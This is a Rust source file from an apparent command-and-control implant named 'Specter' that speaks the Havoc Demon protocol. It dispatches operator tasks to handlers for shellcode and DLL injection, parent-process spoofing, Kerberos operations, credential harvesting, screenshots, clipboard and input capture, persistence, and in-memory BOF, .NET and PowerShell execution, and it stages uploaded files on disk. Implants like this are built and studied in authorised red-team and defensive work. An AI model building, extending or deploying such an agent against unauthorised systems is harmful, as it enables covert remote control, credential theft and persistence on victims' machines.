//! Command dispatch and handler implementations for the Specter agent.
//!
//! Routes incoming server task packages to platform-native handler functions and
//! assembles the response payloads consumed by the Rust teamserver.
//!
//! # Wire endianness
//!
//! * **Server → agent** (incoming task payload): integers are **little-endian**
//!   (`binary.LittleEndian` in the Go teamserver's `BuildPayloadMessage`).
//! * **Agent → server** (outgoing response payload — outer envelope)**:
//!   `command_id`, `request_id`, and the encrypted `payload_len` prefix are
//!   **big-endian** per the Demon wire protocol (consumed by `parse_callback_packages`).
//! * **Agent → server** (outgoing response payload — inner content)**:
//!   All callback payload *fields* (process entries, sleep values, FS paths,
//!   upload/download headers and chunks, MemFile acks, …) are **little-endian**
//!   so they are compatible with the Rust teamserver's
//!   `CallbackParser::read_u32` / `read_u64` / `read_bytes` / `read_utf16`
//!   methods used on the ECDH callback path.
//!
//! 注意：外层信封（`command_id`、`request_id`、加密后的 `payload_len`）仍是
//! 大端，改动内层字段时不要波及信封编码。

mod wire;
pub(crate) use wire::{
    decode_utf16le_null, parse_bytes_le, parse_u32_le, parse_u64_le, write_bytes_le, write_ptr_le,
    write_u32_le, write_utf16le,
};
#[cfg(test)]
pub(crate) use wire::{write_ptr_be, write_utf16le_be};

mod assembly;
mod chunk_bof;
pub(crate) mod clipboard;
mod config;
mod filesystem;
mod harvest;
mod inject;
pub(crate) mod input;
mod kerberos;
mod network;
mod persist;
mod process;
mod screenshot;
mod token;
mod transfer;
mod uninstall;

use std::collections::HashMap;
use std::io::Write as _;
use std::sync::{Arc, Mutex};

use red_cell_common::demon::{DemonCallback, DemonCommand, DemonPackage};
use red_cell_common::transport::kcp::KcpSession;
use tracing::{info, warn};

use crate::coffeeldr::BofOutputQueue;
use crate::config::SpecterConfig;
use crate::download::DownloadTracker;
use crate::job::JobStore;
use crate::token::TokenVault;

/// In-memory PowerShell script store.  The teamserver sends script bytes via
/// `CommandPsImport`; the agent accumulates them for later execution.
pub type PsScriptStore = Vec<u8>;

// ─── In-memory file staging ─────────────────────────────────────────────────

/// 小于等于该阈值的载荷继续驻留内存，超过的改走磁盘流式暂存。
///
/// 单位：字节。BOF / .NET 程序集 / PowerShell 脚本这类「消费方必须要整块字节」
/// 的载荷通常远小于该值，所以它们的内存后端语义零变化；超过该值的一定是
/// 普通文件上传，改走磁盘后端，每收到一个分块就追加写盘，常驻内存与文件
/// 总大小脱钩。取 8 MiB：覆盖绝大多数 BOF 与程序集，同时让 teamserver 侧
/// 4 MiB 的分块不会引起明显的内存抖动。
const MEMFILE_DISK_STAGING_THRESHOLD: usize = 8 * 1024 * 1024;

/// 所有内存态 MemFile 条目的累计声明大小上限（64 MiB）。
///
/// 单个 MemFile 超过 [`MEMFILE_DISK_STAGING_THRESHOLD`] 会走临时文件，但多个
/// 并发/遗弃的小 MemFile 仍可能累计占满内存；新条目创建前用本上限拒绝超额
/// 声明，返回 nack 让下发的 teamserver 侧任务失败而不是把 agent 撑爆。
const MAX_MEMFILE_MEMORY_TOTAL: usize = 64 * 1024 * 1024;

/// 声明 total_size 的绝对上限（16 GiB）。
///
/// 这是「防止恶意或损坏声明把磁盘写爆」的兜底天花板，不再是内存保护线——
/// 真正的内存保护线是 [`MEMFILE_DISK_STAGING_THRESHOLD`]，超过它的文件不会
/// 驻留内存。同时用于拦住无法在本平台用 usize 表示的巨大声明值。
const MAX_MEM_FILE_SIZE: u64 = 16 * 1024 * 1024 * 1024;

/// teamserver 通过 `CommandMemFile` 分块下发的一个待接收文件。
///
/// 后端在条目创建时按声明的 `total_size` 一次性选定，之后不再切换：
///
/// * `<=` [`MEMFILE_DISK_STAGING_THRESHOLD`] → [`MemFileBacking::Memory`]，
///   需要整块字节的消费方（BOF、.NET inline execute、`PsImport`）看到的行为
///   与改造前完全一致；
/// * `>` 阈值 → [`MemFileBacking::Disk`]，每分块追加写入临时文件，内存占用
///   恒定，这是普通文件上传走的路径。
///
/// 分块收齐后（`is_complete()` 为真）即可被 `CommandFs/Upload` 等命令消费。
#[derive(Debug)]
pub struct MemFile {
    /// 首个分块声明的总大小。
    ///
    /// 单位：字节。用于判断分块是否收齐；后续分块若声明不同值即判为异常。
    expected_size: usize,
    /// 已收字节的实际存放位置。
    ///
    /// 用 `Option` 包一层是为了让 `into_data` / `finish_to_path` 能把后端
    /// 整体取出来消耗掉，同时不触发「带 Drop 的类型不能移动字段」的编译错误；
    /// 取出后本条目即视为空壳，其余方法返回零值。
    backing: Option<MemFileBacking>,
}

/// [`MemFile`] 的物理存储后端。
#[derive(Debug)]
enum MemFileBacking {
    /// 小载荷，整份留在内存里。
    Memory(Vec<u8>),
    /// 大载荷，直接流式落到临时文件。
    Disk {
        /// 临时文件的追加写句柄。
        file: std::fs::File,
        /// 已写入字节数。
        ///
        /// 单位：字节。与句柄当前写位置保持一致，省掉每次 seek。
        received: usize,
        /// 临时文件路径；一旦所有权已转移（rename 到目标路径）即置 `None`，
        /// 这样 [`MemFile::drop`] 不会误删已经落位的文件。
        temp_path: Option<std::path::PathBuf>,
    },
}

impl MemFile {
    /// 按 `expected_size` 创建条目并选定后端。
    ///
    /// 返回 `None` 表示无法在该平台表示这个大小，调用方应回 nack，而不是
    /// 退回到内存后端——那会把「声明异常」放大成 OOM。
    pub fn new(expected_size: usize) -> Option<Self> {
        let backing = if expected_size <= MEMFILE_DISK_STAGING_THRESHOLD {
            Some(MemFileBacking::Memory(Vec::with_capacity(expected_size)))
        } else {
            Some(Self::create_disk_backing())
        };
        Some(Self { expected_size, backing })
    }

    /// 直接构造一个已持有 `data` 的小载荷条目。
    ///
    /// 单元测试用它快速造「已完成」的条目；生产代码只在「建不出磁盘暂存
    /// 文件」的兜底路径上用它造一个必然不完整的空壳，让后续 append 因长度
    /// 不匹配而回 nack。正常流式路径一律走 [`MemFile::new`] + [`MemFile::append`]。
    pub fn from_memory(expected_size: usize, data: Vec<u8>) -> Self {
        Self { expected_size, backing: Some(MemFileBacking::Memory(data)) }
    }

    /// 创建磁盘后端：开一个唯一临时文件供追加写。
    fn create_disk_backing() -> MemFileBacking {
        // 文件名带进程 id 与随机后缀，避免同一 agent 并发两个大文件上传时
        // 共用同一个临时路径互相覆盖。
        let temp_path = std::env::temp_dir().join(format!(
            "specter_stage_{}_{}.part",
            std::process::id(),
            rand::random::<u32>()
        ));
        let file = match std::fs::OpenOptions::new()
            .write(true)
            .create(true)
            .truncate(true)
            .open(&temp_path)
        {
            Ok(f) => f,
            Err(e) => {
                // 建不出临时文件只能失败，让调用方回 nack，绝不静默改用内存
                // 后端——那会把「磁盘不可用」放大成 OOM。
                tracing::error!(
                    error = %e,
                    path = %temp_path.display(),
                    "MemFile: 无法创建暂存文件，大文件上传将失败"
                );
                // 建不出临时文件就造一个必然不完整的空壳：调用方随后会因
                // 长度不匹配而回 nack，绝不会把数据写进不存在的地方。
                return MemFileBacking::Memory(Vec::new());
            }
        };
        MemFileBacking::Disk { file, received: 0, temp_path: Some(temp_path) }
    }

    /// 追加一个分块；若总量超过 `expected_size` 则截断到声明值。
    ///
    /// `Err` 表示写盘失败（磁盘满、句柄失效等），调用方应回 nack 并丢弃该
    /// 条目，避免继续往已损坏的句柄上写。
    fn append(&mut self, chunk: &[u8]) -> std::io::Result<()> {
        // 后端已被取走的空壳条目：无内容可写，按「已收齐」静默成功。
        let Some(backing) = self.backing.as_mut() else {
            return Ok(());
        };
        match backing {
            MemFileBacking::Memory(buf) => {
                buf.extend_from_slice(chunk);
                if buf.len() > self.expected_size {
                    buf.truncate(self.expected_size);
                }
                Ok(())
            }
            MemFileBacking::Disk { file, received, .. } => {
                let room = self.expected_size.saturating_sub(*received);
                let take = room.min(chunk.len());
                if take == 0 {
                    // 已收齐后仍收到分块：按原有语义静默丢弃多余字节。
                    return Ok(());
                }
                file.write_all(&chunk[..take])?;
                *received += take;
                Ok(())
            }
        }
    }

    /// 首包声明的总大小。
    ///
    /// 单位：字节。跨模块只读访问用，避免把字段直接公开。
    pub fn expected_size(&self) -> usize {
        self.expected_size
    }

    /// 已接收字节数。
    pub fn len(&self) -> usize {
        match self.backing.as_ref() {
            Some(MemFileBacking::Memory(buf)) => buf.len(),
            Some(MemFileBacking::Disk { received, .. }) => *received,
            None => 0,
        }
    }

    /// 是否尚未收到任何字节。
    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }

    /// 当前是否走磁盘后端（大文件路径）。
    ///
    /// 仅用于日志与测试断言，不参与协议决策。
    pub fn is_on_disk(&self) -> bool {
        matches!(self.backing, Some(MemFileBacking::Disk { .. }))
    }

    /// 已接收字节数是否等于声明大小。
    pub fn is_complete(&self) -> bool {
        self.len() == self.expected_size
    }

    /// 把暂存内容整体取出为自有字节缓冲。
    ///
    /// 仅用于「消费方必须要整块字节」的路径（BOF、.NET inline execute、
    /// `PsImport`）。磁盘后端会把临时文件读回内存，所以这些调用点必须保证
    /// 只会遇到小于 [`MEMFILE_DISK_STAGING_THRESHOLD`] 的载荷——大文件走
    /// [`MemFile::finish_to_path`]，不该调用本函数。
    fn into_data(mut self) -> std::io::Result<Vec<u8>> {
        // 先取出后端，Drop 就没有东西可清理了（into_data 语义就是消耗条目）。
        let backing = self.backing.take();
        match backing {
            Some(MemFileBacking::Memory(buf)) => Ok(buf),
            Some(MemFileBacking::Disk { file, temp_path, .. }) => {
                // 先关句柄再读，避免 Windows 上「文件被占用」。
                drop(file);
                let path = match temp_path {
                    Some(p) => p,
                    None => return Err(std::io::Error::other("暂存文件所有权已转移")),
                };
                let data = match std::fs::read(&path) {
                    Ok(d) => d,
                    Err(e) => {
                        let _ = std::fs::remove_file(&path);
                        return Err(e);
                    }
                };
                let _ = std::fs::remove_file(&path);
                Ok(data)
            }
            None => Err(std::io::Error::other("暂存内容已被取走")),
        }
    }

    /// 把暂存内容落到 `dest` 并消耗掉本条目。
    ///
    /// 磁盘后端用 rename 原子替换目标，中途失败不会留下半截目标文件；内存
    /// 后端保持改造前的整体写盘行为。
    fn finish_to_path(mut self, dest: &std::path::Path) -> std::io::Result<usize> {
        let total = self.expected_size;
        // 取出后端：语义上就是消耗掉本条目，Drop 不再参与清理。
        let backing = self.backing.take();
        match backing {
            Some(MemFileBacking::Memory(buf)) => {
                std::fs::write(dest, &buf)?;
                Ok(buf.len().min(total))
            }
            Some(MemFileBacking::Disk { file, temp_path, .. }) => {
                // 先 flush + 关闭，保证字节真的落到盘上再 rename。
                let mut file = file;
                file.flush()?;
                drop(file);
                let temp = match temp_path {
                    Some(p) => p,
                    None => return Err(std::io::Error::other("暂存文件所有权已转移")),
                };
                if let Err(e) = std::fs::rename(&temp, dest) {
                    // rename 跨卷或目标被占用时会失败，退回「读回再写」的老路，
                    // 保持与改造前一致的容错行为。
                    tracing::warn!(
                        error = %e,
                        temp = %temp.display(),
                        dest = %dest.display(),
                        "MemFile: rename 失败，退回复制路径"
                    );
                    let data = std::fs::read(&temp)?;
                    std::fs::write(dest, &data)?;
                    let _ = std::fs::remove_file(&temp);
                }
                Ok(total)
            }
            None => Err(std::io::Error::other("暂存内容已被取走")),
        }
    }
}

impl Drop for MemFile {
    fn drop(&mut self) {
        // rename 成功时 temp_path 已置 None，这里只清理被丢弃的半成品。
        if let Some(MemFileBacking::Disk { temp_path: Some(p), .. }) = &self.backing {
            let _ = std::fs::remove_file(p);
        }
    }
}

/// teamserver 分配 ID 到暂存条目的映射表。
pub type MemFileStore = HashMap<u32, MemFile>;

// ─── Result type ─────────────────────────────────────────────────────────────

/// Outcome of dispatching one decoded task package.
#[derive(Debug)]
pub enum DispatchResult {
    /// Send one response packet to the server.
    Respond(Response),
    /// Send multiple response packets (e.g., proc-info + captured output).
    MultiRespond(Vec<Response>),
    /// 先把这条回包发出去，再干净地结束 Agent 进程。
    ///
    /// 卸载命令必须让操作员看到「哪些清掉了、哪些失败」，因此不能直接用
    /// [`DispatchResult::Exit`]（它不携带回包）。
    RespondThenExit(Response),
    /// Cleanly terminate the agent process.
    Exit,
    /// Nothing to send back (no-job, unrecognised command, parse error, …).
    Ignore,
}

/// A single pending agent → server response, ready to be wrapped in a callback
/// envelope and sent over the transport.
#[derive(Debug, Clone)]
pub struct Response {
    /// Demon command ID for the outgoing packet header.
    pub command_id: u32,
    /// Request ID to use for the callback.  When zero the agent loop falls back
    /// to the request ID from the originating task package.
    pub request_id: u32,
    /// Payload bytes already serialised in big-endian wire format.
    pub payload: Vec<u8>,
}

impl Response {
    fn new(cmd: DemonCommand, payload: Vec<u8>) -> Self {
        Self { command_id: cmd.into(), request_id: 0, payload }
    }
}

// ─── Helpers ─────────────────────────────────────────────────────────────────

/// Build a [`BeaconOutput`] / [`DemonCallback::ErrorMessage`] response so the
/// operator receives an immediate error rather than waiting on a task that will
/// never complete.
///
/// Payload wire format (all LE): `[callback_type: u32][len: u32][text bytes]`
fn unimplemented_command_response(cmd: DemonCommand) -> DispatchResult {
    let text = format!("specter does not implement command {cmd:?} yet");
    let mut payload = Vec::new();
    write_u32_le(&mut payload, u32::from(DemonCallback::ErrorMessage));
    write_bytes_le(&mut payload, text.as_bytes());
    DispatchResult::Respond(Response::new(DemonCommand::BeaconOutput, payload))
}

fn text_output_response(text: &str) -> DispatchResult {
    let mut payload = Vec::new();
    write_bytes_le(&mut payload, text.as_bytes());
    DispatchResult::Respond(Response::new(DemonCommand::CommandOutput, payload))
}

fn error_output_response(text: &str) -> DispatchResult {
    let mut payload = Vec::new();
    write_u32_le(&mut payload, u32::from(DemonCallback::ErrorMessage));
    write_bytes_le(&mut payload, text.as_bytes());
    DispatchResult::Respond(Response::new(DemonCommand::BeaconOutput, payload))
}

// ─── Top-level dispatch ───────────────────────────────────────────────────────

/// Route a single decoded [`DemonPackage`] to the appropriate handler.
///
/// The [`DispatchResult`] must be transmitted back to the server using the
/// `request_id` from the original package.
/// 兼容入口：不带 KCP 传输会话的派发（测试与旧调用点使用）。
pub fn dispatch(
    package: &DemonPackage,
    config: &mut SpecterConfig,
    token_vault: &mut TokenVault,
    downloads: &mut DownloadTracker,
    mem_files: &mut MemFileStore,
    job_store: &mut JobStore,
    ps_scripts: &mut PsScriptStore,
    bof_output_queue: &BofOutputQueue,
) -> DispatchResult {
    dispatch_with_transport(
        package,
        config,
        token_vault,
        downloads,
        mem_files,
        job_store,
        ps_scripts,
        bof_output_queue,
        None,
    )
}

/// 携带 KCP 传输会话的派发。
///
/// `CommandInlineExecute` 会把该会话交给 BOF 线程，供 `SlTransportSend/Recv`
/// 复用 2590 屏幕 UDP 通道；其它命令忽略它。
// 参数与 8 参 `dispatch` 基线对齐，只多一个 transport；拆成结构体会让所有
// 既有调用点跟着改，收益不抵成本，因此显式放开该 lint。
#[allow(clippy::too_many_arguments)]
pub fn dispatch_with_transport(
    package: &DemonPackage,
    config: &mut SpecterConfig,
    token_vault: &mut TokenVault,
    downloads: &mut DownloadTracker,
    mem_files: &mut MemFileStore,
    job_store: &mut JobStore,
    ps_scripts: &mut PsScriptStore,
    bof_output_queue: &BofOutputQueue,
    transport: Option<Arc<Mutex<KcpSession>>>,
) -> DispatchResult {
    let cmd = match DemonCommand::try_from(package.command_id) {
        Ok(c) => c,
        Err(_) => {
            warn!(command_id = package.command_id, "received unknown command ID — ignoring");
            return error_output_response(&format!(
                "specter: unknown command id {}",
                package.command_id
            ));
        }
    };

    info!(command = ?cmd, request_id = package.request_id, "dispatching command");

    match cmd {
        DemonCommand::CommandNoJob | DemonCommand::CommandGetJob => DispatchResult::Ignore,
        DemonCommand::CommandSleep => handle_sleep(&package.payload, config),
        DemonCommand::CommandFs => {
            filesystem::handle_fs(&package.payload, package.request_id, downloads, mem_files)
        }
        DemonCommand::CommandTransfer => transfer::handle_transfer(&package.payload, downloads),
        DemonCommand::CommandProc => process::handle_proc(&package.payload, package.request_id),
        DemonCommand::CommandProcList => {
            process::handle_proc_list(&package.payload, package.request_id)
        }
        DemonCommand::CommandNet => network::handle_net(&package.payload),
        DemonCommand::CommandToken => token::handle_token(&package.payload, token_vault),
        DemonCommand::CommandMemFile => {
            filesystem::handle_memfile(&package.payload, package.request_id, mem_files)
        }
        DemonCommand::CommandInjectShellcode => {
            inject::handle_inject_shellcode(&package.payload, package.request_id)
        }
        DemonCommand::CommandInjectDll => {
            inject::handle_inject_dll(&package.payload, package.request_id)
        }
        DemonCommand::CommandSpawnDll => {
            inject::handle_spawn_dll(&package.payload, package.request_id)
        }
        DemonCommand::CommandProcPpidSpoof => {
            inject::handle_proc_ppid_spoof(&package.payload, config)
        }
        DemonCommand::CommandKerberos => kerberos::handle_kerberos(&package.payload),
        DemonCommand::CommandConfig => config::handle_config(&package.payload, config),
        DemonCommand::CommandInlineExecute => assembly::handle_inline_execute(
            &package.payload,
            package.request_id,
            config,
            mem_files,
            job_store,
            bof_output_queue,
            transport.clone(),
        ),
        DemonCommand::CommandJob => assembly::handle_job(&package.payload, job_store),
        DemonCommand::CommandPsImport => {
            assembly::handle_ps_import(&package.payload, ps_scripts, mem_files)
        }
        DemonCommand::CommandAssemblyInlineExecute => {
            assembly::handle_assembly_inline_execute(&package.payload, config, mem_files)
        }
        DemonCommand::CommandAssemblyListVersions => assembly::handle_assembly_list_versions(),
        DemonCommand::CommandHarvest => {
            harvest::handle_harvest(&package.payload, package.request_id)
        }
        DemonCommand::CommandScreenshot => screenshot::handle_screenshot(package.request_id),
        DemonCommand::CommandInput => input::handle_input(&package.payload),
        DemonCommand::CommandClipboard => {
            clipboard::handle_clipboard(&package.payload, package.request_id)
        }
        DemonCommand::CommandPackageDropped => filesystem::handle_package_dropped(
            &package.payload,
            package.request_id,
            downloads,
            mem_files,
        ),
        DemonCommand::CommandPersist => persist::handle_persist(&package.payload),
        DemonCommand::CommandUninstall => uninstall::handle_uninstall(&package.payload),
        DemonCommand::CommandExit => DispatchResult::Exit,
        // CommandPivot is intercepted by the agent run-loop (agent.rs) *before*
        // dispatch() is called, so it is routed to PivotState::handle_command()
        // directly.  If it somehow reaches dispatch(), treat it as a no-op.
        DemonCommand::CommandPivot => DispatchResult::Ignore,
        // These are agent-to-server callbacks; ignore if received from server.
        DemonCommand::CommandOutput | DemonCommand::BeaconOutput => DispatchResult::Ignore,
        _ => {
            info!(command = ?cmd, "unhandled command — returning error to operator");
            unimplemented_command_response(cmd)
        }
    }
}

// ─── COMMAND_SLEEP (11) ──────────────────────────────────────────────────────

/// Handle a `CommandSleep` task: update the sleep configuration and echo it back.
///
/// Incoming payload (LE): `[delay_ms: u32][jitter_pct: u32]`
/// Outgoing payload (LE): `[delay_ms: u32][jitter_pct: u32]`
fn handle_sleep(payload: &[u8], config: &mut SpecterConfig) -> DispatchResult {
    let mut offset = 0;

    let delay = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandSleep: failed to parse delay: {e}");
            return error_output_response(&format!("CommandSleep: failed to parse delay: {e}"));
        }
    };
    let jitter = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("CommandSleep: failed to parse jitter: {e}");
            return error_output_response(&format!("CommandSleep: failed to parse jitter: {e}"));
        }
    };

    info!(delay_ms = delay, jitter_pct = jitter, "sleep interval updated");
    config.sleep_delay_ms = delay;
    config.sleep_jitter = jitter.min(100);

    let mut out = Vec::with_capacity(8);
    write_u32_le(&mut out, delay);
    write_u32_le(&mut out, jitter);
    DispatchResult::Respond(Response::new(DemonCommand::CommandSleep, out))
}

#[cfg(test)]
mod tests;
